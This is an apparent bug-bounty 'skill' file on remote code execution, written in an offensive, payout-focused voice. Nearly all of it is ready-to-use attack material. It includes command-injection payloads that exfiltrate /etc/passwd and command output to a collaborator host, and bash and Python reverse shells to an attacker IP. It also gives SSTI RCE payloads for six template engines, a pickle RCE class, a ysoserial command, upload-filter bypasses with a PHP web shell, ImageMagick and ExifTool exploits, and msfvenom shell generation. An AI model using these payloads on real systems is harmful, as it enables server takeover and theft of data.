# Skill: RCE (Remote Code Execution)

## Why RCE Is The Holy Grail
RCE = instant Critical = $10,000 to $100,000+ at major programs.
Even partial RCE (file write, blind command execution) is worth pursuing for hours.
Every lead matters. Never dismiss a potential RCE vector.

## RCE Attack Vectors

## 1. Command Injection

### Where to Look
```
# Any feature that "runs something" server-side:
- DNS lookup / ping tools
- Port scanners
- Traceroute / network utilities  
- Domain validators
- SSL certificate checkers
- Screenshot / thumbnail generators
- Document converters (HTML→PDF, etc.)
- Code execution features (Jupyter, online IDEs)
- CI/CD pipeline triggers
- Shell-based file processing
- Image metadata extraction (exiftool, imagemagick)
```

### Payloads
```bash
# Basic detection (use Burp Collaborator to catch blind)
; ping -c 3 COLLABORATOR.oast.fun
| ping -c 3 COLLABORATOR.oast.fun
& ping -c 3 COLLABORATOR.oast.fun
`ping -c 3 COLLABORATOR.oast.fun`
$(ping -c 3 COLLABORATOR.oast.fun)
%0a ping -c 3 COLLABORATOR.oast.fun

# Windows
; ping COLLABORATOR.oast.fun
| ping COLLABORATOR.oast.fun
& ping COLLABORATOR.oast.fun
%0d%0a ping COLLABORATOR.oast.fun

# Blind output via DNS
; nslookup $(whoami).COLLABORATOR.oast.fun
; curl http://$(whoami).COLLABORATOR.oast.fun

# Blind output via HTTP
; curl https://COLLABORATOR.oast.fun/?output=$(id|base64)
; wget -O- https://COLLABORATOR.oast.fun/?d=$(cat /etc/passwd|base64)

# Reverse shell (after confirmed blind RCE)
; bash -i >& /dev/tcp/YOUR_IP/4444 0>&1
; python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("YOUR_IP",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")'
```

## 2. SSTI (Server-Side Template Injection)

### Detection Canary
```
# Mathematical — if the math is evaluated, SSTI exists
{{7*7}}           → 49 (Jinja2, Twig)
${7*7}            → 49 (FreeMarker, Velocity)
<%= 7*7 %>        → 49 (ERB Ruby)
#{7*7}            → 49 (Pebble, Thymeleaf)
*{7*7}            → 49 (Spring EL)
```

### RCE Payloads by Engine

#### Jinja2 (Python/Flask)
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

#### Twig (PHP)
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
```

#### FreeMarker (Java)
```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

#### Velocity (Java)
```java
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
```

#### ERB (Ruby)
```ruby
<%= `id` %>
<%= system('id') %>
```

#### Smarty (PHP)
```php
{system('id')}
{php}echo `id`;{/php}
```

## 3. Deserialization

### Java Deserialization
```bash
# Detection: look for base64 blobs starting with "rO0" in cookies/params
# rO0ABXQ = Java serialized object header

# Exploitation with ysoserial
java -jar ysoserial.jar CommonsCollections6 'curl https://COLLABORATOR.oast.fun' | base64

# Gadget chains: CommonsCollections1-6, Spring, Hibernate, Groovy, BeanShell
```

### PHP Object Injection
```php
# Look for unserialize() on user input
# Check for magic methods: __destruct(), __wakeup(), __toString()
# Common in: cookies, hidden form fields, local file includes

# Example: file deletion via __destruct
O:8:"UserData":1:{s:8:"filename";s:11:"/etc/passwd";}
```

### Python Pickle
```python
# If pickle.loads() on user input → instant RCE
import pickle, os, base64
class RCE(object):
    def __reduce__(self):
        return (os.system, ('curl https://COLLABORATOR.oast.fun',))
        
payload = base64.b64encode(pickle.dumps(RCE())).decode()
```

## 4. File Upload RCE

### Bypass Extension Filters
```bash
# PHP variations
.php, .php3, .php4, .php5, .php7, .phtml, .phar, .phps
.php.jpg, .php%00.jpg, .php;.jpg
shell.PHP (case)

# ASP.NET variations  
.asp, .aspx, .ashx, .asmx, .cer, .asa

# JSP
.jsp, .jspx, .jsw, .jsv, .jspf

# Null byte (old PHP)
shell.php%00.jpg
```

### Content-Type Bypass
```
# Change Content-Type to: image/jpeg, image/png
# While keeping .php extension or PHP content
```

### Magic Bytes Bypass
```bash
# Prepend image magic bytes to your PHP shell
echo -e "\xFF\xD8\xFF\xE0<?php system(\$_GET['cmd']); ?>" > shell.php.jpg
```

### Dangerous File Types
```bash
# SVG (XSS + XXE)
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.cookie)</script>
</svg>

# DOCX/XLSX (XXE)
# Rename malicious XML files inside the ZIP

# .htaccess (Apache)
AddType application/x-httpd-php .jpg
# Now any .jpg is executed as PHP

# web.config (IIS)
<?xml version="1.0"?><configuration><system.webServer><handlers><add name="PHP" path="*.jpg" verb="*" modules="IsapiModule" scriptProcessor="C:\php\php5isapi.dll"/></handlers></system.webServer></configuration>
```

## 5. ImageMagick / ExifTool RCE

### ImageMagick (CVE-2016-3714 "ImageTragick")
```bash
# In an uploaded image file (SVG/MVG format):
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/"|curl https://COLLABORATOR.oast.fun)'
pop graphic-context
```

### ExifTool (CVE-2021-22204)
```bash
# DjVu file with malicious metadata
# Insert payload in EXIF data
exiftool -Comment='$(curl https://COLLABORATOR.oast.fun)' upload.jpg
```

## Tools
```bash
# Automatic SSTI detection
tplmap -u "https://target.com/page?name=INJECT" --os-shell

# Command injection
commix -u "https://target.com/ping?host=INJECT"

# Reverse shell listener
nc -lvnp 4444

# Generate shells
msfvenom -p linux/x64/shell_reverse_tcp LHOST=YOUR_IP LPORT=4444 -f elf > shell.elf
```

## Impact Statement Template
> "An attacker can execute arbitrary operating system commands on the server 
> hosting [target.com] by exploiting [vulnerability type] in [feature]. 
> We confirmed code execution by retrieving the server's /etc/passwd file 
> and executing 'id' (result: uid=33(www-data)). This gives full control 
> of the server and all data it processes."
